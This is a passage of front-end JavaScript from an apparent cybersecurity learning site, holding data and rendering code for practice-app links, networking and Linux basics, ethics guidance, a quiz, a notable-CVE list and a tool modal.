    { icon: '🎓', name: 'WebGoat', desc: 'Deliberately insecure application by OWASP for teaching web application security lessons. Designed as a training tool.', tags: ['Java', 'OWASP', 'Training'], url: 'https://github.com/WebGoat/WebGoat' },
    { icon: '🐛', name: 'bWAPP', desc: 'Buggy Web Application - A PHP app with 100+ web vulnerabilities for ethical hacking and security testing practice.', tags: ['PHP', '100+ Vulns', 'All Levels'], url: 'https://www.itsecgames.com' },
    { icon: '🧬', name: 'Mutillidae', desc: 'Deliberately vulnerable web app with OWASP Top 10, SQL injection, XSS, and more. Available as a VMware image.', tags: ['PHP', 'OWASP', 'VM Available'], url: 'https://github.com/webpwnized/mutillidae' },
    { icon: '🧪', name: 'VulnHub VMs', desc: 'Collection of intentionally vulnerable VMs for offline practice. Download, deploy, and hack at your own pace.', tags: ['Offline', 'Various', 'All Levels'], url: 'https://vulnhub.com' }
];

const networkingData = {
    osi: [
        { layer: '7 - Application', proto: 'HTTP, FTP, SMTP, DNS, SSH', desc: 'User-facing protocols and services' },
        { layer: '6 - Presentation', proto: 'SSL/TLS, JPEG, ASCII, MPEG', desc: 'Data formatting, encryption, compression' },
        { layer: '5 - Session', proto: 'NetBIOS, RPC, PPTP', desc: 'Manages sessions between applications' },
        { layer: '4 - Transport', proto: 'TCP, UDP', desc: 'End-to-end communication, ports, reliability' },
        { layer: '3 - Network', proto: 'IP, ICMP, OSPF, BGP', desc: 'Routing, addressing, packet forwarding' },
        { layer: '2 - Data Link', proto: 'Ethernet, ARP, MAC, Switches', desc: 'Frame delivery, MAC addressing, error detection' },
        { layer: '1 - Physical', proto: 'Cables, Hubs, Signals, Fibers', desc: 'Raw bit transmission over physical medium' }
    ],
    ports: [
        { port: '21', service: 'FTP', desc: 'File Transfer Protocol - unencrypted file transfers' },
        { port: '22', service: 'SSH', desc: 'Secure Shell - encrypted remote access (also SCP, SFTP)' },
        { port: '23', service: 'Telnet', desc: 'Unencrypted remote access - avoid, use SSH instead' },
        { port: '25', service: 'SMTP', desc: 'Simple Mail Transfer Protocol - sending emails' },
        { port: '53', service: 'DNS', desc: 'Domain Name System - resolves domain names to IPs' },
        { port: '80', service: 'HTTP', desc: 'Hypertext Transfer Protocol - unencrypted web traffic' },
        { port: '110', service: 'POP3', desc: 'Post Office Protocol - email retrieval' },
        { port: '143', service: 'IMAP', desc: 'Internet Message Access Protocol - email sync' },
        { port: '443', service: 'HTTPS', desc: 'HTTP Secure - encrypted web traffic (TLS/SSL)' },
        { port: '445', service: 'SMB', desc: 'Server Message Block - Windows file sharing' },
        { port: '3306', service: 'MySQL', desc: 'MySQL database server' },
        { port: '3389', service: 'RDP', desc: 'Remote Desktop Protocol - Windows remote access' },
        { port: '5432', service: 'PostgreSQL', desc: 'PostgreSQL database server' },
        { port: '8080', service: 'HTTP-Alt', desc: 'Common alternative HTTP port (proxies, apps)' }
    ],
    subnetting: '<p>Subnetting divides a network into smaller sub-networks for security and performance.</p><ul><li><strong>Class A:</strong> 0.0.0.0 - 127.255.255.255 (/8) - 16M hosts</li><li><strong>Class B:</strong> 128.0.0.0 - 191.255.255.255 (/16) - 65K hosts</li><li><strong>Class C:</strong> 192.0.0.0 - 223.255.255.255 (/24) - 254 hosts</li><li><strong>Private ranges:</strong> 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16</li><li><strong>192.168.1.0/24</strong> = 254 usable hosts (192.168.1.1 - 192.168.1.254)</li></ul>',
    tcpUdp: '<p><strong>TCP</strong> (Transmission Control Protocol): Connection-oriented, reliable, ordered delivery. Uses 3-way handshake (SYN > SYN-ACK > ACK). Used for HTTP, SSH, FTP, email.</p><p><strong>UDP</strong> (User Datagram Protocol): Connectionless, fast, no guarantee of delivery. Used for DNS queries, streaming, gaming, VoIP.</p>'
};

const linuxData = [
    { group: 'File Navigation', cmds: [
        { cmd: 'pwd', desc: 'Print current working directory' },
        { cmd: 'ls -la', desc: 'List all files with details' },
        { cmd: 'cd /path/to/dir', desc: 'Change directory' },
        { cmd: 'find / -name "file"', desc: 'Find file by name system-wide' },
        { cmd: 'locate filename', desc: 'Quick file search using database' },
        { cmd: 'tree', desc: 'Display directory structure as tree' }
    ]},
    { group: 'File Operations', cmds: [
        { cmd: 'cp source dest', desc: 'Copy file or directory' },
        { cmd: 'mv old new', desc: 'Move or rename file' },
        { cmd: 'rm file', desc: 'Remove file (rm -rf for force)' },
        { cmd: 'cat file', desc: 'Display file contents' },
        { cmd: 'less file', desc: 'View large files with scrolling' },
        { cmd: 'head -n 20 file', desc: 'Show first 20 lines' }
    ]},
    { group: 'Permissions', cmds: [
        { cmd: 'ls -la', desc: 'View file permissions' },
        { cmd: 'chmod 755 file', desc: 'Set read/write/execute permissions' },
        { cmd: 'chmod +x script.sh', desc: 'Make file executable' },
        { cmd: 'chown user:group file', desc: 'Change file owner' },
        { cmd: 'sudo command', desc: 'Run command as root' },
        { cmd: 'umask 022', desc: 'Set default permission mask' }
    ]},
    { group: 'Processes & System', cmds: [
        { cmd: 'ps aux', desc: 'List all running processes' },
        { cmd: 'top / htop', desc: 'Real-time process monitor' },
        { cmd: 'kill PID', desc: 'Terminate a process' },
        { cmd: 'df -h', desc: 'Show disk usage' },
        { cmd: 'free -h', desc: 'Show memory usage' },
        { cmd: 'uname -a', desc: 'Show kernel information' }
    ]},
    { group: 'Networking', cmds: [
        { cmd: 'ip addr show', desc: 'Show network interfaces' },
        { cmd: 'netstat -tuln', desc: 'List listening ports' },
        { cmd: 'ss -tuln', desc: 'Modern netstat alternative' },
        { cmd: 'curl URL', desc: 'Make HTTP requests' },
        { cmd: 'wget URL', desc: 'Download files from web' },
        { cmd: 'ssh user@host', desc: 'Secure remote login' }
    ]},
    { group: 'Text Processing', cmds: [
        { cmd: 'grep -r "pattern" .', desc: 'Search files recursively' },
        { cmd: 'awk \'{print $1}\' file', desc: 'Extract columns from text' },
        { cmd: 'sed -i \'s/old/new/g\' file', desc: 'Find and replace in file' },
        { cmd: 'sort file | uniq', desc: 'Sort and remove duplicates' },
        { cmd: 'wc -l file', desc: 'Count lines in file' },
        { cmd: 'cat file | grep x | sort', desc: 'Chain commands with pipes' }
    ]},
    { group: 'Package Management', cmds: [
        { cmd: 'apt update', desc: 'Update package lists (Debian/Kali)' },
        { cmd: 'apt install package', desc: 'Install a package' },
        { cmd: 'apt remove package', desc: 'Remove a package' },
        { cmd: 'dpkg -i file.deb', desc: 'Install .deb package manually' },
        { cmd: 'pip install package', desc: 'Install Python package' },
        { cmd: 'snap install package', desc: 'Install snap package' }
    ]}
];

const ethicsData = [
    { title: 'Authorization Is Everything', content: '<p>Never test any system without <strong>explicit written permission</strong>. Unauthorized access is a crime in virtually every country, regardless of your intentions.</p><div class="warning-box"><div class="warning-title">Critical Rule</div><p>"But I was just testing" is NOT a legal defense. Without authorization, penetration testing is hacking - and hacking is illegal.</p></div><ul><li>Get a <strong>signed contract</strong> or scope document before touching any system</li><li>Verify the person granting permission has <strong>authority</strong> to do so</li><li>Document all permissions and keep records</li></ul>' },
    { title: 'Scope & Rules of Engagement', content: '<p>Define clear boundaries before any testing begins:</p><ul><li><strong>In-scope systems:</strong> Specific IPs, domains, and applications you may test</li><li><strong>Out-of-scope systems:</strong> Systems you must NOT touch (e.g., production databases, third-party services)</li><li><strong>Testing windows:</strong> When testing is permitted (often after business hours)</li><li><strong>Prohibited techniques:</strong> Methods that could cause denial of service or data loss</li><li><strong>Emergency contacts:</strong> Who to call if something goes wrong</li></ul>' },
    { title: 'Responsible Disclosure', content: '<p>When you find a vulnerability, report it properly:</p><ol><li><strong>Document everything:</strong> Steps to reproduce, affected systems, potential impact</li><li><strong>Contact the vendor:</strong> Use their security contact or bug bounty program</li><li><strong>Allow reasonable time:</strong> Give them 90 days to fix before public disclosure</li><li><strong>Coordinate publication:</strong> Work with them on a disclosure timeline</li><li><strong>Never exploit for personal gain:</strong> Don\'t steal data, install backdoors, or profit from vulnerabilities</li></ol><div class="info-box"><div class="info-title">Best Practice</div><p>Follow ISO/IEC 29147 (vulnerability disclosure) and ISO/IEC 30111 (vulnerability handling) guidelines.</p></div>' },
    { title: 'Key Laws to Know', content: '<p>Understanding legal frameworks protects you from liability:</p><ul><li><strong>CFAA (US):</strong> Computer Fraud and Abuse Act - Criminalizes unauthorized access to computer systems</li><li><strong>Computer Misuse Act (UK):</strong> Makes it illegal to access computers without authorization</li><li><strong>GDPR (EU):</strong> Strict data protection regulations affecting how you handle found data</li><li><strong>State/Country laws:</strong> Additional local laws may apply - always research your jurisdiction</li></ul><div class="warning-box"><div class="warning-title">Remember</div><p>Even within a bug bounty program, going out of scope or exceeding authorized testing can result in legal action.</p></div>' },
    { title: 'Professional Conduct', content: '<ul><li><strong>Confidentiality:</strong> Never share found vulnerabilities with unauthorized parties</li><li><strong>Integrity:</strong> Don\'t modify data, create accounts, or plant backdoors during testing</li><li><strong>Availability:</strong> Avoid actions that could cause service disruption</li><li><strong>Report writing:</strong> Document findings professionally with evidence and remediation steps</li><li><strong>Continuous learning:</strong> Stay updated on legal changes and ethical standards</li><li><strong>Mentorship:</strong> Help newcomers understand ethical boundaries</li></ul>' }
];

const quizData = [
    { q: 'What does OSI stand for in networking?', options: ['Open System Interconnection', 'Open Source Integration', 'Operating System Interface', 'Online Security Infrastructure'], answer: 0, explanation: 'The OSI (Open System Interconnection) model defines 7 layers of network communication from physical to application.' },
    { q: 'Which port number is used by HTTPS?', options: ['80', '21', '443', '8080'], answer: 2, explanation: 'HTTPS uses port 443 for encrypted web traffic. Port 80 is for unencrypted HTTP.' },
    { q: 'What is the primary purpose of a firewall?', options: ['Encrypt data at rest', 'Monitor and filter network traffic', 'Store passwords securely', 'Compress files for transfer'], answer: 1, explanation: 'A firewall monitors and filters incoming and outgoing network traffic based on predetermined security rules.' },
    { q: 'Which tool is commonly used for network scanning and port discovery?', options: ['Wireshark', 'Nmap', 'Metasploit', 'John the Ripper'], answer: 1, explanation: 'Nmap (Network Mapper) is the industry standard for network discovery and security auditing.' },
    { q: 'What does SQL Injection target?', options: ['Network routers', 'Database queries', 'Email servers', 'DNS records'], answer: 1, explanation: 'SQL Injection exploits vulnerabilities in database-driven applications by inserting malicious SQL code into queries.' },
    { q: 'What is a Zero-Day vulnerability?', options: ['A bug found after 30 days', 'A vulnerability unknown to the vendor with no patch', 'A vulnerability in zero-trust systems', 'A flaw that only works on day 0'], answer: 1, explanation: 'A zero-day is a vulnerability unknown to the vendor, meaning there is no patch available when it is exploited.' },
    { q: 'Which of these is an example of social engineering?', options: ['Buffer overflow attack', 'Phishing email', 'SQL injection', 'Port scanning'], answer: 1, explanation: 'Phishing is social engineering - manipulating people into revealing sensitive information through deceptive emails.' },
    { q: 'What does the CIA triad stand for?', options: ['Control, Identification, Authorization', 'Confidentiality, Integrity, Availability', 'Central, Independent, Access', 'Configuration, Inspection, Audit'], answer: 1, explanation: 'The CIA triad is the foundation of information security: Confidentiality, Integrity, and Availability.' },
    { q: 'What is the purpose of a VPN?', options: ['Encrypt web traffic only', 'Create an encrypted tunnel for secure communication', 'Scan for vulnerabilities', 'Block all network traffic'], answer: 1, explanation: 'A VPN creates an encrypted tunnel between your device and a remote server, protecting data in transit.' },
    { q: 'Which command in Linux is used to change file permissions?', options: ['chown', 'chmod', 'chgrp', 'umask'], answer: 1, explanation: 'chmod (change mode) modifies file permissions. chown changes ownership, chgrp changes group.' },
    { q: 'What is reconnaissance in ethical hacking?', options: ['Exploiting a vulnerability', 'Gathering information about a target', 'Writing an exploit', 'Removing malware'], answer: 1, explanation: 'Reconnaissance is the information-gathering phase where the hacker collects data about the target before any attack.' },
    { q: 'What does XSS stand for?', options: ['Cross-Site Scripting', 'XML Security Standard', 'Extended System Scan', 'Cross-Server Syntax'], answer: 0, explanation: 'XSS (Cross-Site Scripting) injects malicious scripts into web pages viewed by other users.' },
    { q: 'Which type of attack uses encrypted passwords to gain unauthorized access?', options: ['Phishing', 'Brute Force', 'Man-in-the-Middle', 'DNS Spoofing'], answer: 1, explanation: 'Brute force systematically tries all password combinations until the correct one is found.' },
    { q: 'What should you ALWAYS do before testing a system?', options: ['Install antivirus', 'Get written authorization', 'Enable firewall', 'Create a backup'], answer: 1, explanation: 'Written authorization is mandatory before any penetration testing. Without it, testing is illegal.' },
    { q: 'What is Metasploit primarily used for?', options: ['Network monitoring', 'Exploitation framework', 'Password recovery', 'File encryption'], answer: 1, explanation: 'Metasploit is the world\'s most used penetration testing framework for developing and executing exploit code.' }
];

const cveData = [
    { id: 'CVE-2017-0144', title: 'EternalBlue (MS17-010)', desc: 'SMBv1 remote code execution vulnerability exploited by WannaCry and NotPetya ransomware. Affects unpatched Windows systems.', severity: 'critical', year: 2017, affected: 'Windows XP, 7, 8, Server 2003/2008/2012' },
    { id: 'CVE-2014-0160', title: 'Heartbleed', desc: 'OpenSSL vulnerability allowing attackers to read memory of servers, potentially exposing private keys and user data.', severity: 'critical', year: 2014, affected: 'OpenSSL 1.0.1 - 1.0.1f' },
    { id: 'CVE-2014-6271', title: 'Shellshock', desc: 'Bash shell vulnerability allowing remote code execution via specially crafted environment variables.', severity: 'critical', year: 2014, affected: 'GNU Bash 1.14 - 4.3' },
    { id: 'CVE-2021-44228', title: 'Log4Shell', desc: 'Apache Log4j2 remote code execution via JNDI lookup in logged messages. One of the most severe vulnerabilities ever discovered.', severity: 'critical', year: 2021, affected: 'Apache Log4j 2.0 - 2.14.1' },
    { id: 'CVE-2020-1472', title: 'Zerologon', desc: 'Netlogon elevation of privilege allowing attackers to authenticate as any user and reset domain controller computer accounts.', severity: 'critical', year: 2020, affected: 'Windows Server 2008 - 2019' },
    { id: 'CVE-2021-26855', title: 'ProxyLogon', desc: 'Microsoft Exchange Server SSRF vulnerability chained with RCE. Used in mass exploitation of Exchange servers worldwide.', severity: 'critical', year: 2021, affected: 'Exchange Server 2013, 2016, 2019' },
    { id: 'CVE-2021-34527', title: 'PrintNightmare', desc: 'Windows Print Spooler remote code execution allowing full system control via malicious print drivers.', severity: 'critical', year: 2021, affected: 'Windows 7 - 11, Server 2008 - 2019' },
    { id: 'CVE-2022-22965', title: 'Spring4Shell', desc: 'Spring Framework RCE via data binding on JDK 9+. Allows attackers to upload and execute malicious JSP files.', severity: 'critical', year: 2022, affected: 'Spring Framework 5.3.0 - 5.3.17' },
    { id: 'CVE-2023-34362', title: 'MOVEit Transfer', desc: 'SQL injection vulnerability in Progress MOVEit Transfer exploited to steal data from hundreds of organizations.', severity: 'critical', year: 2023, affected: 'MOVEit Transfer 2021.0 - 2023.0' },
    { id: 'CVE-2019-0708', title: 'BlueKeep', desc: 'RDP remote code execution vulnerability allowing wormable attacks without authentication on unpatched systems.', severity: 'critical', year: 2019, affected: 'Windows 7, Server 2008, XP' },
    { id: 'CVE-2020-0688', title: 'Exchange RCE', desc: 'Microsoft Exchange Server validation vulnerability allowing authenticated RCE with fixed encryption keys.', severity: 'critical', year: 2020, affected: 'Exchange Server 2010 - 2019' },
    { id: 'CVE-2016-5195', title: 'Dirty COW', desc: 'Linux kernel privilege escalation exploiting copy-on-write race condition. Affects nearly all Linux distributions.', severity: 'high', year: 2016, affected: 'Linux kernel 2.6 - 4.8' }
];

let quizState = { current: 0, score: 0, answered: false, selected: -1 };

function renderLearnTab(tabName) {
    const container = document.getElementById('learnContent');
    if (!container) return;

    switch (tabName) {
        case 'glossary': renderGlossary(container); break;
        case 'paths': renderPaths(container); break;
        case 'cheatsheets': renderCheatSheets(container); break;
        case 'certs': renderCerts(container); break;
        case 'ctf': renderCTF(container); break;
        case 'homelab': renderHomeLab(container); break;
        case 'vulnapps': renderVulnApps(container); break;
        case 'networking': renderNetworking(container); break;
        case 'linux': renderLinux(container); break;
        case 'ethics': renderEthics(container); break;
        case 'quiz': renderQuiz(container); break;
        case 'cve': renderCVE(container); break;
        default: renderGlossary(container);
    }
}

function renderGlossary(container) {
    let html = '<div class="learn-section-title">Cybersecurity Glossary</div>';
    html += '<input type="text" class="learn-search" id="glossarySearch" placeholder="Search terms...">';
    html += '<div class="glossary-grid" id="glossaryGrid">';
    glossaryData.forEach(function(item) {
        html += '<div class="glossary-item" data-term="' + item.term.toLowerCase() + ' ' + item.def.toLowerCase() + '">';
        html += '<div class="glossary-term">' + item.term + '</div>';
        html += '<div class="glossary-def">' + item.def + '</div>';
        html += '<span class="glossary-category">' + item.category + '</span>';
        html += '</div>';
    });
    html += '</div>';
    container.innerHTML = html;

    const search = document.getElementById('glossarySearch');
    if (search) {
        search.addEventListener('input', function() {
            const query = this.value.toLowerCase();
            document.querySelectorAll('.glossary-item').forEach(function(item) {
                const match = item.dataset.term.indexOf(query) !== -1;
                item.style.display = match ? '' : 'none';
            });
        });
    }
}

function renderPaths(container) {
    let html = '<div class="learn-section-title">Learning Paths</div>';
    pathsData.forEach(function(path) {
        html += '<div class="path-card">';
        html += '<div class="path-header"><span class="path-badge ' + path.level + '">' + path.level + '</span>';
        html += '<div><div class="path-title">' + path.title + '</div><div class="path-duration">' + path.duration + '</div></div></div>';
        html += '<ol class="path-steps">';
        path.steps.forEach(function(step, i) {
            html += '<li data-step="' + (i + 1) + '">' + step + '</li>';
        });
        html += '</ol></div>';
    });
    container.innerHTML = html;
}

function renderCheatSheets(container) {
    let html = '<div class="learn-section-title">Command Cheat Sheets</div>';
    html += '<div class="cheat-grid">';
    cheatData.forEach(function(sheet) {
        html += '<div class="cheat-card"><div class="cheat-header">' + sheet.name + '</div><div class="cheat-body">';
        sheet.cmds.forEach(function(c) {
            html += '<div class="cheat-cmd"><code>' + c.cmd + '</code><span>' + c.desc + '</span></div>';
        });
        html += '</div></div>';
    });
    html += '</div>';
    container.innerHTML = html;
}

function renderCerts(container) {
    let html = '<div class="learn-section-title">Certification Guide</div>';
    certsData.forEach(function(cert) {
        html += '<div class="cert-card"><div>';
        html += '<div class="cert-name">' + cert.name + '</div>';
        html += '<div class="cert-provider">' + cert.provider + '</div>';
        html += '<div class="cert-desc">' + cert.desc + '</div>';
        html += '<div class="cert-meta"><span class="cert-meta-item"><strong>Study:</strong> ' + cert.duration + '</span>';
        html += '<span class="cert-meta-item"><strong>Format:</strong> ' + cert.questions + '</span></div>';
        html += '</div><div class="cert-level">';
        html += '<span class="cert-difficulty ' + cert.difficulty + '">' + cert.difficulty + '</span>';
        html += '<span class="cert-price">' + cert.price + '</span>';
        html += '</div></div>';
    });
    container.innerHTML = html;
}

function renderCTF(container) {
    let html = '<div class="learn-section-title">CTF & Practice Platforms</div><div class="link-grid">';
    ctfData.forEach(function(site) {
        html += '<a class="link-card" href="' + site.url + '" target="_blank" rel="noopener">';
        html += '<div class="link-card-icon">' + site.icon + '</div>';
        html += '<div class="link-card-title">' + site.name + '</div>';
        html += '<div class="link-card-desc">' + site.desc + '</div>';
        html += '<div class="link-card-tags">';
        site.tags.forEach(function(tag) { html += '<span class="link-tag">' + tag + '</span>'; });
        html += '</div><div class="link-card-visit">Visit Platform →</div></a>';
    });
    html += '</div>';
    container.innerHTML = html;
}

function renderHomeLab(container) {
    let html = '<div class="learn-section-title">Home Lab Setup Guide</div>';
    html += '<div class="warning-box"><div class="warning-title">Safety First</div><p>Always keep vulnerable VMs on an isolated network (Host-Only Adapter). NEVER connect them to your production network or the internet.</p></div>';
    homelabData.forEach(function(step) {
        html += '<div class="guide-block"><h3>' + step.title + '</h3>' + step.content + '</div>';
    });
    container.innerHTML = html;
}

function renderVulnApps(container) {
    let html = '<div class="learn-section-title">Vulnerable Web Applications</div><div class="link-grid">';
    vulnAppsData.forEach(function(app) {
        html += '<a class="link-card" href="' + app.url + '" target="_blank" rel="noopener">';
        html += '<div class="link-card-icon">' + app.icon + '</div>';
        html += '<div class="link-card-title">' + app.name + '</div>';
        html += '<div class="link-card-desc">' + app.desc + '</div>';
        html += '<div class="link-card-tags">';
        app.tags.forEach(function(tag) { html += '<span class="link-tag">' + tag + '</span>'; });
        html += '</div><div class="link-card-visit">Get It →</div></a>';
    });
    html += '</div>';
    container.innerHTML = html;
}

function renderNetworking(container) {
    let html = '<div class="learn-section-title">Networking Fundamentals</div>';

    html += '<div class="guide-block"><h3>OSI Model - 7 Layers</h3>';
    html += '<table class="learn-table"><tr><th>Layer</th><th>Protocols</th><th>Description</th></tr>';
    networkingData.osi.forEach(function(l) {
        html += '<tr><td>' + l.layer + '</td><td>' + l.proto + '</td><td>' + l.desc + '</td></tr>';
    });
    html += '</table></div>';

    html += '<div class="guide-block"><h3>Common Ports & Services</h3>';
    html += '<table class="learn-table"><tr><th>Port</th><th>Service</th><th>Description</th></tr>';
    networkingData.ports.forEach(function(p) {
        html += '<tr><td>' + p.port + '</td><td>' + p.service + '</td><td>' + p.desc + '</td></tr>';
    });
    html += '</table></div>';

    html += '<div class="guide-block"><h3>Subnetting Basics</h3>' + networkingData.subnetting + '</div>';
    html += '<div class="guide-block"><h3>TCP vs UDP</h3>' + networkingData.tcpUdp + '</div>';

    container.innerHTML = html;
}

function renderLinux(container) {
    let html = '<div class="learn-section-title">Linux Essentials for Hackers</div>';
    linuxData.forEach(function(group) {
        html += '<div class="cmd-group"><div class="cmd-group-header">' + group.group + '</div><div class="cmd-group-body">';
        group.cmds.forEach(function(c) {
            html += '<div class="cmd-row"><code>' + c.cmd + '</code><span>' + c.desc + '</span></div>';
        });
        html += '</div></div>';
    });
    container.innerHTML = html;
}

function renderEthics(container) {
    let html = '<div class="learn-section-title">Ethics & Legal</div>';
    ethicsData.forEach(function(section) {
        html += '<div class="guide-block"><h3>' + section.title + '</h3>' + section.content + '</div>';
    });
    container.innerHTML = html;
}

function renderQuiz(container) {
    quizState = { current: 0, score: 0, answered: false, selected: -1 };
    container.innerHTML = '<div class="learn-section-title">Security Knowledge Quiz</div><div class="quiz-container" id="quizContainer"></div>';
    renderQuizQuestion();
}

function renderQuizQuestion() {
    const container = document.getElementById('quizContainer');
    if (!container) return;

    if (quizState.current >= quizData.length) {
        renderQuizResult(container);
        return;
    }

    const q = quizData[quizState.current];
    quizState.answered = false;
    quizState.selected = -1;

    let html = '<div class="quiz-progress">';
    html += '<span>Question ' + (quizState.current + 1) + ' / ' + quizData.length + '</span>';
    html += '<span class="quiz-score">Score: ' + quizState.score + '</span>';
    html += '</div>';

    html += '<div class="quiz-question">';
    html += '<span class="quiz-question-num">Question ' + (quizState.current + 1) + '</span>';
    html += '<div class="quiz-question-text">' + q.q + '</div>';
    html += '<div class="quiz-options">';
    q.options.forEach(function(opt, i) {
        html += '<button class="quiz-option" data-index="' + i + '">' + opt + '</button>';
    });
    html += '</div>';
    html += '<div class="quiz-explanation" id="quizExplanation">' + q.explanation + '</div>';
    html += '<div class="quiz-actions"><button class="quiz-btn" id="quizNext" disabled>Next Question →</button></div>';
    html += '</div>';

    container.innerHTML = html;

    container.querySelectorAll('.quiz-option').forEach(function(btn) {
        btn.addEventListener('click', function() {
            if (quizState.answered) return;
            quizState.answered = true;
            quizState.selected = parseInt(this.dataset.index);

            const correct = q.answer;
            container.querySelectorAll('.quiz-option').forEach(function(b, i) {
                b.disabled = true;
                if (i === correct) b.classList.add('correct');
                else if (i === quizState.selected) b.classList.add('wrong');
            });

            if (quizState.selected === correct) {
                quizState.score++;
                const scoreEl = container.querySelector('.quiz-score');
                if (scoreEl) scoreEl.textContent = 'Score: ' + quizState.score;
            }

            const explanation = document.getElementById('quizExplanation');
            if (explanation) explanation.classList.add('show');

            const nextBtn = document.getElementById('quizNext');
            if (nextBtn) {
                nextBtn.disabled = false;
                nextBtn.textContent = (quizState.current === quizData.length - 1) ? 'See Results' : 'Next Question →';
                nextBtn.addEventListener('click', function() {
                    quizState.current++;
                    renderQuizQuestion();
                });
            }
        });
    });
}

function renderQuizResult(container) {
    const total = quizData.length;
    const score = quizState.score;
    const pct = Math.round((score / total) * 100);

    let msg = '';
    if (pct >= 90) msg = 'Outstanding! You have excellent security knowledge.';
    else if (pct >= 70) msg = 'Good job! Solid understanding with room to grow.';
    else if (pct >= 50) msg = 'Not bad! Review the Learning Paths to improve.';
    else msg = 'Keep studying! Start with the Beginner Learning Path.';

    let html = '<div class="quiz-result">';
    html += '<h3>Quiz Complete</h3>';
    html += '<div class="quiz-result-score">' + score + ' / ' + total + '</div>';
    html += '<div class="quiz-result-msg">' + msg + ' (' + pct + '%)</div>';
    html += '<button class="quiz-btn" id="quizRestart">Restart Quiz</button>';
    html += '</div>';

    container.innerHTML = html;

    const restartBtn = document.getElementById('quizRestart');
    if (restartBtn) {
        restartBtn.addEventListener('click', function() {
            renderQuiz(container);
        });
    }
}

function renderCVE(container) {
    let html = '<div class="learn-section-title">Notable CVE Database</div>';
    html += '<div class="cve-grid">';
    cveData.forEach(function(cve) {
        html += '<div class="cve-card">';
        html += '<div class="cve-id">' + cve.id + '</div>';
        html += '<div class="cve-title">' + cve.title + '</div>';
        html += '<div class="cve-desc">' + cve.desc + '</div>';
        html += '<div class="cve-meta"><span class="cve-severity ' + cve.severity + '">' + cve.severity + '</span>';
        html += '<span class="cve-year">' + cve.year + '</span></div>';
        html += '<div class="cve-affected"><strong>Affected:</strong> ' + cve.affected + '</div>';
        html += '</div>';
    });
    html += '</div>';
    container.innerHTML = html;
}

// ============================================
// MATRIX RAIN BACKGROUND
// ============================================

function initMatrixRain() {
    try {
        const canvas = document.createElement('canvas');
        canvas.className = 'matrix-canvas';
        canvas.style.cssText = 'position: fixed; top: 0; left: 0; width: 100%; height: 100%; pointer-events: none; z-index: -1; opacity: 0.15;';
        document.body.appendChild(canvas);

        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;

        const chars = 'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ';
        const fontSize = 14;
        const columns = canvas.width / fontSize;
        const drops = [];

        for (let i = 0; i < columns; i++) drops[i] = 1;

        function draw() {
            ctx.fillStyle = 'rgba(5, 5, 16, 0.05)';
            ctx.fillRect(0, 0, canvas.width, canvas.height);
            ctx.fillStyle = '#00ff88';
            ctx.font = fontSize + 'px monospace';

            for (let i = 0; i < drops.length; i++) {
                const text = chars.charAt(Math.floor(Math.random() * chars.length));
                ctx.fillText(text, i * fontSize, drops[i] * fontSize);
                if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
                drops[i]++;
            }
        }

        setInterval(draw, 50);

        window.addEventListener('resize', function() {
            canvas.width = window.innerWidth;
            canvas.height = window.innerHeight;
        });
    } catch (err) {
        console.error('Matrix rain failed:', err);
    }
}

// ============================================
// TOOL MODAL SYSTEM
// ============================================

const toolModal = document.createElement('div');
toolModal.id = 'toolModal';
toolModal.className = 'modal-overlay';
toolModal.innerHTML = '<div class="modal-container"><div class="modal-header"><div class="modal-close" id="closeToolModal">✕</div><div class="modal-badge" id="modalCategory"></div><h1 id="modalTitle">Tool Name</h1></div><div class="modal-body"><div class="modal-section"><h2>Overview</h2><p id="modalDescription"></p></div><div class="modal-section"><h2>Installation</h2><div class="install-tabs"><button class="install-tab active" data-os="linux">Linux</button><button class="install-tab" data-os="windows">Windows</button><button class="install-tab" data-os="macos">macOS</button></div><div class="install-content"><div class="install-pane active" id="install-linux"></div><div class="install-pane" id="install-windows"></div><div class="install-pane" id="install-macos"></div></div></div><div class="modal-section" id="protocol-section"><h2>Step-by-Step Guide</h2><ol class="protocol-list" id="modalProtocol"></ol></div><div class="modal-section" id="commands-section"><h2>Command Reference</h2><div class="cmd-grid" id="modalCommands"></div></div><div class="modal-section" id="output-section"><h2>Expected Output</h2><div class="output-box" id="modalOutput"></div></div><div class="modal-section" id="usecases-section"><h2>Common Use Cases</h2><ul class="use-cases" id="modalUseCases"></ul></div><div class="modal-action-bar" style="margin-top:30px; padding:20px; background:#0a0a12; border:1px solid #2a2a3a; border-radius:8px; display:flex; gap:15px; justify-content:center;"><button class="btn btn-exec" id="btnExecTool" style="background:#00ff88; color:#0a0a0f;">EXECUTE IN TERMINAL</button><button class="btn btn-link" id="btnLinkTool" style="background:transparent; color:#00ff88; border:1px solid #00ff88;">VISIT OFFICIAL WEBSITE</button></div><div class="modal-warning" style="margin-top:20px;">⚠️ <strong>Legal Disclaimer:</strong> Only test systems you own or have explicit written permission to test. Unauthorized testing may violate laws and terms of service.</div></div></div>';
document.body.appendChild(toolModal);

let currentToolDoc = null;
let currentToolInfo = null;

function openToolModal(toolName) {
    try {
        const doc = toolDocs[toolName];
        const tool = findTool(toolName);

        if (!doc && !tool) return;

        currentToolDoc = doc;
        currentToolInfo = tool;

        document.getElementById('modalTitle').textContent = doc ? doc.title : tool.name;
        document.getElementById('modalCategory').textContent = doc ? doc.category : tool.category.trim().toUpperCase();
        document.getElementById('modalDescription').textContent = doc ? doc.description : tool.description;

        const hasFullDocs = !!doc;
        document.getElementById('protocol-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('commands-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('output-section').style.display = hasFullDocs ? 'block' : 'none';
        document.getElementById('usecases-section').style.display = hasFullDocs ? 'block' : 'none';

        if (hasFullDocs) {
            document.getElementById('install-linux').innerHTML = '<pre>' + doc.install.linux + '</pre>';
            document.getElementById('install-windows').innerHTML = '<pre>' + doc.install.windows + '</pre>';
            document.getElementById('install-macos').innerHTML = '<pre>' + doc.install.macos + '</pre>';

            const protocolList = document.getElementById('modalProtocol');
            protocolList.innerHTML = '';
            doc.protocol.forEach(function(p) {
                const li = document.createElement('li');
                li.innerHTML = '<strong>' + p.step + '</strong> ' + p.detail;
                protocolList.appendChild(li);
            });

            const cmdGrid = document.getElementById('modalCommands');
            cmdGrid.innerHTML = '';
            doc.commands.forEach(function(c) {
                const card = document.createElement('div');
